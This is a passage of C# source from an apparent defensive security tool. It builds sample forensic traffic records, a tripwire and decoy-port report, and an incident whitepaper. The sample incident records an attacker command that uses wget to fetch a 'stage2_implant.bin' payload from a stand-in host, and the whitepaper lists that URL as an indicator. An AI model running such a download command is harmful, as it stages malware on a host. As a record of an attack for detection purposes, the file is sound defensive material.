                    LocalPort = 54318,
                    RemoteIp = "185.199.108.133",
                    RemotePort = 443,
                    Protocol = "TCP",
                    Direction = "OUT",
                    MacAddress = "GW 00:53:00:00:01:FE",
                    SiteOrDomain = "cdn-mirror.eu.example.de",
                    PortAndService = "TCP/443 (HTTPS)",
                    ProcessId = 5310,
                    ProcessName = "curl.exe",
                    ActorCategory = "Process",
                    ActorDisplay = "curl.exe (5310) [CLI]",
                    CountryCode = "DE",
                    Verdict = "LOGGED",
                    ByteTelemetryMeasured = true,
                    TelemetryNote = "Kernel TCP EStats",
                    BytesReceived = 52428800L,
                    BytesSent = 327680L,
                    TotalBytes = 52756480L,
                    AvgBytesPerSec = 63257.0,
                    PeakBytesPerSec = 2621440.0,
                    LastBytesPerSec = 63257.0
                },
                new ForensicTransferRecord
                {
                    SessionId = "FT-04",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-55).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddSeconds(-1).ToString("o"),
                    IsActiveNow = true,
                    ConnectionType = "Ethernet",
                    InterfaceName = "Ethernet",
                    InterfaceMac = "00:53:00:1A:2B:3C",
                    InterfaceLinkSpeed = "1 Gbps",
                    LocalIp = "192.0.2.25",
                    LocalPort = 3389,
                    RemoteIp = "192.0.2.15",
                    RemotePort = 51840,
                    Protocol = "TCP",
                    Direction = "IN",
                    MacAddress = "00:53:00:1A:42:10",
                    SiteOrDomain = "admin-ws.corp.example",
                    PortAndService = "TCP/3389 (RDP)",
                    ProcessId = 1924,
                    ProcessName = "svchost.exe",
                    ActorCategory = "Service",
                    ActorDisplay = "svchost.exe [TermService] (1924)",
                    CountryCode = "LAN",
                    Verdict = "ALLOWED",
                    ByteTelemetryMeasured = true,
                    TelemetryNote = "Kernel TCP EStats",
                    BytesReceived = 8912896L,
                    BytesSent = 41943040L,
                    TotalBytes = 50855936L,
                    AvgBytesPerSec = 15415.0,
                    PeakBytesPerSec = 1468006.0,
                    LastBytesPerSec = 21800.0
                },
                new ForensicTransferRecord
                {
                    SessionId = "FT-05",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-9).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddMinutes(-9).AddSeconds(2).ToString("o"),
                    IsActiveNow = false,
                    ConnectionType = "Wi-Fi",
                    InterfaceName = "Wi-Fi",
                    InterfaceMac = "00:53:00:4F:81:9A",
                    InterfaceLinkSpeed = "866 Mbps",
                    LocalIp = "192.0.2.88",
                    LocalPort = 54299,
                    RemoteIp = "77.88.55.242",
                    RemotePort = 443,
                    Protocol = "TCP",
                    Direction = "OUT",
                    MacAddress = "GW 00:53:00:00:01:FE",
                    SiteOrDomain = "mc.yandex.ru",
                    PortAndService = "TCP/443 (HTTPS)",
                    ProcessId = 6388,
                    ProcessName = "msedge.exe",
                    ActorCategory = "Browser",
                    ActorDisplay = "msedge.exe (6388) [Browser]",
                    CountryCode = "RU",
                    Verdict = "BLOCKED",
                    ByteTelemetryMeasured = true,
                    TelemetryNote = "Kernel TCP EStats",
                    BytesReceived = 0L,
                    BytesSent = 0L,
                    TotalBytes = 0L,
                    AvgBytesPerSec = 0.0,
                    PeakBytesPerSec = 0.0
                },
                new ForensicTransferRecord
                {
                    SessionId = "FT-06",
                    FirstSeenUtcIso = baseUtc.AddMinutes(-24).ToString("o"),
                    LastSeenUtcIso = baseUtc.AddMinutes(-23).ToString("o"),
                    IsActiveNow = false,
                    ConnectionType = "Ethernet",
                    InterfaceName = "Ethernet",
                    InterfaceMac = "00:53:00:1A:2B:3C",
                    InterfaceLinkSpeed = "1 Gbps",
                    LocalIp = "192.0.2.25",
                    LocalPort = 58214,
                    RemoteIp = "1.1.1.1",
                    RemotePort = 53,
                    Protocol = "UDP",
                    Direction = "OUT",
                    MacAddress = "GW 00:53:00:00:01:FE",
                    SiteOrDomain = "cloudflare-dns.com",
                    PortAndService = "UDP/53 (DNS)",
                    ProcessId = 1420,
                    ProcessName = "svchost.exe",
                    ActorCategory = "Service",
                    ActorDisplay = "svchost.exe [Dnscache] (1420)",
                    CountryCode = "AU",
                    Verdict = "ALLOWED",
                    ByteTelemetryMeasured = false,
                    TelemetryNote = "UDP (No EStats)",
                    BytesReceived = 0L,
                    BytesSent = 0L,
                    TotalBytes = 0L,
                    AvgBytesPerSec = 0.0,
                    PeakBytesPerSec = 0.0
                }
            };

            long sumRx = 0, sumTx = 0;
            double maxPeak = 0;
            int measured = 0;
            for (int i = 0; i < rows.Count; i++)
            {
                if (rows[i].ByteTelemetryMeasured)
                {
                    measured++;
                    sumRx += rows[i].BytesReceived;
                    sumTx += rows[i].BytesSent;
                    if (rows[i].PeakBytesPerSec > maxPeak) maxPeak = rows[i].PeakBytesPerSec;
                }
            }

            return new ForensicTransferQueryReport
            {
                SelectedInterfaceFilter = "ALL",
                SocketEstatsActive = true,
                TimezoneLabel = UserDisplaySettings.Current.TimezoneShortBadge,
                QueryWindowSummary = "All Recorded Forensic Transfer Flows (Zulu / UTC)",
                ActiveConnectionType = "Ethernet",
                ActiveInterfaceName = "Ethernet",
                ActiveInterfaceIp = "192.0.2.25",
                ActiveInterfaceMac = "00:53:00:1A:2B:3C",
                ActiveInterfaceLinkSpeed = "1 Gbps",
                ActiveInterfaceRxBytes = 4187593114L,
                ActiveInterfaceTxBytes = 988421386L,
                ActiveInterfaceTotalBytes = 5176014500L,
                ActiveInterfaceTotalText = "4.82 GB",
                MatchedRecordsCount = rows.Count,
                MeasuredRecordsCount = measured,
                QueriedBytesReceived = sumRx,
                QueriedBytesSent = sumTx,
                QueriedTotalBytes = sumRx + sumTx,
                QueriedPeakBytesPerSec = maxPeak,
                InterfaceBreakdowns = new List<ForensicInterfaceBreakdownRow>
                {
                    new ForensicInterfaceBreakdownRow
                    {
                        InterfaceName = "Ethernet",
                        ConnectionType = "Ethernet",
                        IpAddress = "192.0.2.25",
                        MacAddress = "00:53:00:1A:2B:3C",
                        LinkSpeed = "1 Gbps",
                        IsUp = true,
                        MatchedSessions = 4,
                        MeasuredSessions = 3,
                        QueriedBytesReceived = 245891072L,
                        QueriedBytesSent = 57212928L,
                        QueriedTotalBytes = 303104000L,
                        QueriedTotalText = "289.06 MB",
                        OsTotalBytes = 5176014500L,
                        OsTotalText = "4.82 GB"
                    },
                    new ForensicInterfaceBreakdownRow
                    {
                        InterfaceName = "Wi-Fi",
                        ConnectionType = "Wi-Fi",
                        IpAddress = "192.0.2.88",
                        MacAddress = "00:53:00:4F:81:9A",
                        LinkSpeed = "866 Mbps",
                        IsUp = true,
                        MatchedSessions = 2,
                        MeasuredSessions = 2,
                        QueriedBytesReceived = 94371840L,
                        QueriedBytesSent = 4194304L,
                        QueriedTotalBytes = 98566144L,
                        QueriedTotalText = "94.00 MB",
                        OsTotalBytes = 642147942L,
                        OsTotalText = "612.40 MB"
                    }
                },
                Records = rows
            };
        }

        private static ThreatVaultOverviewReport BuildSampleV500ThreatVaultOverview()
        {
            string nowIso = DateTime.UtcNow.ToString("o", System.Globalization.CultureInfo.InvariantCulture);
            ThreatVaultOverviewReport rep = new ThreatVaultOverviewReport();
            rep.StatusHeadline = "Baseline: 123 files + Boot (INTACT) · Trip Wires: 12 across 4 profiles · Decoy Sandboxes: 4 listening · Vault: 1 specimens (0.2 / 512 MB)";
            rep.VaultUsedBytes = 214016;
            rep.VaultMaxBytes = 512L * 1024L * 1024L;
            rep.StealthAlertActive = true;
            rep.ProtectedProfilesCount = 4;
            rep.FileSystemAudit4663Status = "ENABLED";
            rep.FileSystemAudit4663Enabled = true;
            rep.DecoyFirewallRuleStatus = "ACTIVE (Scoped to WinSecurePC.Service.exe TCP 2222,2323,8088,4445)";
            rep.Settings.HasArchiveRecoveryPassphrase = true;

            rep.BaselineSummary = new SystemBaselineSummary
            {
                BaselineCreatedUtcIso = nowIso,
                LastSweepUtcIso = nowIso,
                BaselineIdleCpuPct = 0.6,
                BaselineMemoryUsedMb = 14820,
                BaselineMemoryTotalMb = 65536,
                StartupProcessesCount = 142,
                RunningServicesCount = 96,
                HashedSystemFilesCount = 68,
                PersistenceEntriesCount = 24,
                VerifiedOsUpdatesCount = 2,
                TamperDriftAlertsCount = 0,
                PqcSignatureBadge = "CNSA 2.0 ML-DSA-87 Sealed",
                BootChain = new BootChainIntegritySummary
                {
                    BootMode = "UEFI + GPT",
                    SecureBootState = "ENABLED",
                    PhysicalDrive0MbrSha384 = "9f84c2e047b1928374a5d6e7f8091a2b3c4d5e6f708192a3",
                    GptHeaderSha384 = "4b7c8d9e0f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f90",
                    PartitionVbrSha384 = "7e6d5c4b3a291807f6e5d4c3b2a1908f7e6d5c4b3a291807",
                    EfiBootMgrSha384 = "3c2b1a0987654321fedcba9876543210abcdef1234567890",
                    OverallVerdict = "INTACT"
                }
            };

            rep.BaselineArtifacts.Add(new BaselineArtifactRecord
            {
                Category = "BootSector",
                Name = "PhysicalDrive0 Sector 0 (Protective MBR)",
                PathOrLocation = @"\\.\PhysicalDrive0 [LBA 0 · 512 B]",
                Sha384Hex = "9f84c2e047b1928374a5d6e7f8091a2b3c4d5e6f708192a3",
                SizeBytes = 512,
                SignerSummary = "UEFI + GPT",
                OwnerAccount = "Hardware Disk 0",
                Status = "VERIFIED",
                LastModifiedUtcIso = nowIso
            });
            rep.BaselineArtifacts.Add(new BaselineArtifactRecord
            {
                Category = "EfiSystemPartition",
                Name = @"ESP Vol1: EFI\Microsoft\Boot\bootmgfw.efi",
                PathOrLocation = @"\\?\GLOBALROOT\Device\HarddiskVolume1\EFI\Microsoft\Boot\bootmgfw.efi",
                Sha384Hex = "3c2b1a0987654321fedcba9876543210abcdef1234567890",
                SizeBytes = 3087240,
                SignerSummary = "Hidden FAT32 UEFI System Partition Bootloader",
                OwnerAccount = "UEFI ESP (HarddiskVolume1)",
                Status = "VERIFIED",
                LastModifiedUtcIso = nowIso
            });
            rep.BaselineArtifacts.Add(new BaselineArtifactRecord
            {
                Category = "SystemBinary",
                Name = "lsass.exe",
                PathOrLocation = @"C:\Windows\System32\lsass.exe",
                Sha384Hex = "d28a941e7f5c3102948ab76c54d3210fe98a76b54c3210ab",
                SizeBytes = 104288,
                SignerSummary = "MS_ROOT_VERIFIED · Microsoft Windows",
                OwnerAccount = @"NT SERVICE\TrustedInstaller",
                Status = "VERIFIED",
                LastModifiedUtcIso = nowIso
            });
            rep.BaselineArtifacts.Add(new BaselineArtifactRecord
            {
                Category = "Driver",
                Name = "tcpip.sys",
                PathOrLocation = @"C:\Windows\System32\drivers\tcpip.sys",
                Sha384Hex = "61a8b9c0d1e2f3a4b5c6d7e8f90123456789abcdef012345",
                SizeBytes = 3284992,
                SignerSummary = "MS_CATALOG_VERIFIED · Microsoft Windows",
                OwnerAccount = @"NT SERVICE\TrustedInstaller",
                Status = "OS_UPDATED",
                LastModifiedUtcIso = nowIso
            });
            rep.BaselineArtifacts.Add(new BaselineArtifactRecord
            {
                Category = "WmiSubscription",
                Name = "WMI Filter: SCM Event Log Filter",
                PathOrLocation = @"root\subscription:__EventFilter.SCM Event Log Filter",
                Sha384Hex = "18f7e6d5c4b3a291807f6e5d4c3b2a1908f7e6d5c4b3a291",
                SizeBytes = 64,
                SignerSummary = "select * from MSFT_SCMEventLogEvent",
                OwnerAccount = "WMI Repository",
                Status = "VERIFIED",
                LastModifiedUtcIso = nowIso
            });

            rep.TripwireFiles.Add(new TripwireDecoyFileRecord
            {
                SlotId = "Analyst:TW-SSH-01",
                ProfileOwner = "Analyst",
                DecoyCategory = "SSH Private Key",
                FileName = "id_ecdsa_corp_vault_gw01",
                DirectoryPath = @"C:\Users\Analyst\.ssh\bastion_keys",
                FullPath = @"C:\Users\Analyst\.ssh\bastion_keys\id_ecdsa_corp_vault_gw01",
                CanaryId = "CNRY-ANALYST-8F42A9",
                CanaryUsername = "svc_bastion_analyst_8f42",
                Sha384Hex = "8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f0a9b8c7d6e5f",
                SizeBytes = 412,
                GenerationCount = 1,
                KernelSaclAttached = true,
                SearchIndexExcluded = true,
                Status = "TRIPPED",
                LastWriteUtcIso = "2026-09-18T14:22:11.0000000Z"
            });
            rep.TripwireFiles.Add(new TripwireDecoyFileRecord
            {
                SlotId = "SecondaryOp:TW-SSH-01",
                ProfileOwner = "SecondaryOp",
                DecoyCategory = "SSH Private Key",
                FileName = "id_ed25519_finops_jumpbox",
                DirectoryPath = @"C:\Users\SecondaryOp\.ssh\bastion_keys",
                FullPath = @"C:\Users\SecondaryOp\.ssh\bastion_keys\id_ed25519_finops_jumpbox",
                CanaryId = "CNRY-SECONDARYO-3D91E0",
                CanaryUsername = "svc_bastion_secondaryo_3d91",
                Sha384Hex = "5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c3b2a",
                SizeBytes = 408,
                GenerationCount = 1,
                KernelSaclAttached = true,
                SearchIndexExcluded = true,
                Status = "INTACT",
                LastWriteUtcIso = "2026-08-04T09:47:39.0000000Z"
            });
            rep.TripwireFiles.Add(new TripwireDecoyFileRecord
            {
                SlotId = "Public:TW-SHARE-01",
                ProfileOwner = "Public",
                DecoyCategory = "Shared NAS / Backup Credentials",
                FileName = "fileserver_smb_backup_vault.conf",
                DirectoryPath = @"C:\Users\Public\Documents\SharedVaultEscrow",
                FullPath = @"C:\Users\Public\Documents\SharedVaultEscrow\fileserver_smb_backup_vault.conf",
                CanaryId = "CNRY-PUBLIC-7C19B2",
                CanaryUsername = "nas_repl_7c19",
                Sha384Hex = "2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b",
                SizeBytes = 342,
                GenerationCount = 1,
                KernelSaclAttached = true,
                SearchIndexExcluded = true,
                Status = "INTACT",
                LastWriteUtcIso = "2026-10-11T19:15:04.0000000Z"
            });

            rep.FrozenProcesses.Add(new FrozenCulpritProcessRecord
            {
                Pid = 18420,
                ProcessName = "cred_harvester.exe",
                ExecutablePath = @"C:\Users\Public\Downloads\cred_harvester.exe",
                FrozenAtUtcIso = nowIso,
                Reason = "0s Multi-Decoy Sweep"
            });

            rep.DecoyPorts.Add(new DecoyPortListenerStatus { Port = 2222, ProtocolPersona = "SSH-2.0 Corporate Bastion Sandbox", State = "LISTENING (ISOLATED SANDBOX)", TotalHits = 1, LastAttackerEndpoint = "203.0.113.74:51842" });
            rep.DecoyPorts.Add(new DecoyPortListenerStatus { Port = 2323, ProtocolPersona = "Telnet Core Switch CLI Sandbox", State = "LISTENING (ISOLATED SANDBOX)", TotalHits = 2, LastAttackerEndpoint = "198.51.100.88:49210" });
            rep.DecoyPorts.Add(new DecoyPortListenerStatus { Port = 8088, ProtocolPersona = "HTTP Enterprise Vault Portal Sandbox", State = "LISTENING (ISOLATED SANDBOX)", TotalHits = 0, LastAttackerEndpoint = "—" });
            rep.DecoyPorts.Add(new DecoyPortListenerStatus { Port = 4445, ProtocolPersona = "SMB / RPC File-Share Trap Sandbox", State = "LISTENING (ISOLATED SANDBOX)", TotalHits = 0, LastAttackerEndpoint = "—" });

            rep.Incidents.Add(new DeceptionIncidentEventRecord
            {
                IncidentId = "INC-20261214-170412-9F2A",
                TimestampUtcIso = nowIso,
                SourceKind = "DECOY_PORT_SANDBOX",
                Severity = "CRITICAL",
                TargetArtifact = "Inbound Port 2323/TCP (Telnet Core Switch CLI Sandbox)",
                MatchedCanaryId = "CNRY-8F42A91C (id_ed25519_prod_bastion)",
                AttackerIpOrAccount = "198.51.100.88:49210",
                AttackerGeoSummary = "Synthetic Lab [US]",
                CulpritProcessOrBanner = "Interactive Auth (svc_bastion_8f42)",
                CapturedCommandsOrAction = "$ whoami | $ wget http://198.51.100.200/stage2_implant.bin -O /tmp/upd"
            });

            rep.VaultSpecimens.Add(new MalwareVaultSpecimenRecord
            {
                SpecimenId = "SPEC-20261214-170412-A81F02",
                CapturedUtcIso = nowIso,
                OriginalFileName = "sandbox_port2323_stage_cmd.txt [DEFANGED]",
                CaptureSource = "DECOY_PORT_SANDBOX",
                EncryptedVaultSizeBytes = 214016,
                Sha256Hex = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                EncryptionSuite = "AES-256-GCM + PBKDF2-SHA512 (600k) + ML-DSA-87",
                UniquePasswordProtected = "••••••••••••••••••••••••",
                MitreTechniques = "T1046 -> T1078 (Canary Replay) -> T1059"
            });

            rep.WhitePapers.Add(new ThreatWhitePaperReportRecord
            {
                ReportId = "WP-20261214-170412-9F2A",
                GeneratedUtcIso = nowIso,
                Title = "WP-20261214-170412-9F2A: DECOY_PORT_SANDBOX (Port 2323 Canary Replay)",
                MitreMatrixLine = "T1046 -> T1078 (Canary Account Replay) -> T1021",
                PqcSignatureBadge = "CNSA 2.0 ML-DSA-87 Signed · SHA384:4f91a8c2e017b3d5",
                FullMarkdownBody =
                    "# WinSecurePC Threat Intelligence & Incident WhitePaper (WP-20261214-170412-9F2A)\r\n\r\n" +
                    "## 1. Executive 5W1H Attribution & Intrusion Breakdown\r\n" +
                    "- **WHO:** 198.51.100.88:49210 (Interactive Auth replaying `svc_bastion_8f42`)\r\n" +
                    "- **WHAT:** Stolen local SSH Trip Wire Canary credential replayed against isolated Decoy Port 2323 Sandbox + stage-2 dropper staging.\r\n" +
                    "- **WHERE:** Isolated In-Memory Decoy Sandbox (Zero real host OS access) cross-linked to `id_ed25519_prod_bastion` (`CNRY-8F42A91C`).\r\n" +
                    "- **WHEN:** " + nowIso + "\r\n" +
                    "- **WHY:** Lateral movement attempt and stage-2 implant deployment.\r\n" +
                    "- **HOW:** Contained inside virtual sandbox; payload sealed in Password-Encrypted Malware Vault (`SPEC-20261214-170412-A81F02`); remote IOCs logged without auto-blocking.\r\n\r\n" +
                    "## 2. Observed Indicators of Compromise (Logged Only — Not Auto-Blocked)\r\n" +
                    "- `198.51.100.88`\r\n" +
                    "- `http://198.51.100.200/stage2_implant.bin`\r\n"
            });
            return rep;
        }

        private static string ResolveProjectBaseDir(string startDir)
        {
            string cur = startDir;
            for (int i = 0; i < 4 && !string.IsNullOrEmpty(cur); i++)
            {
                if (File.Exists(Path.Combine(cur, "data", "geoip.bin")))
                {
                    return cur;
                }
                DirectoryInfo parent = Directory.GetParent(cur);
                cur = parent != null ? parent.FullName : null;
            }
            return startDir;
        }
    }
}
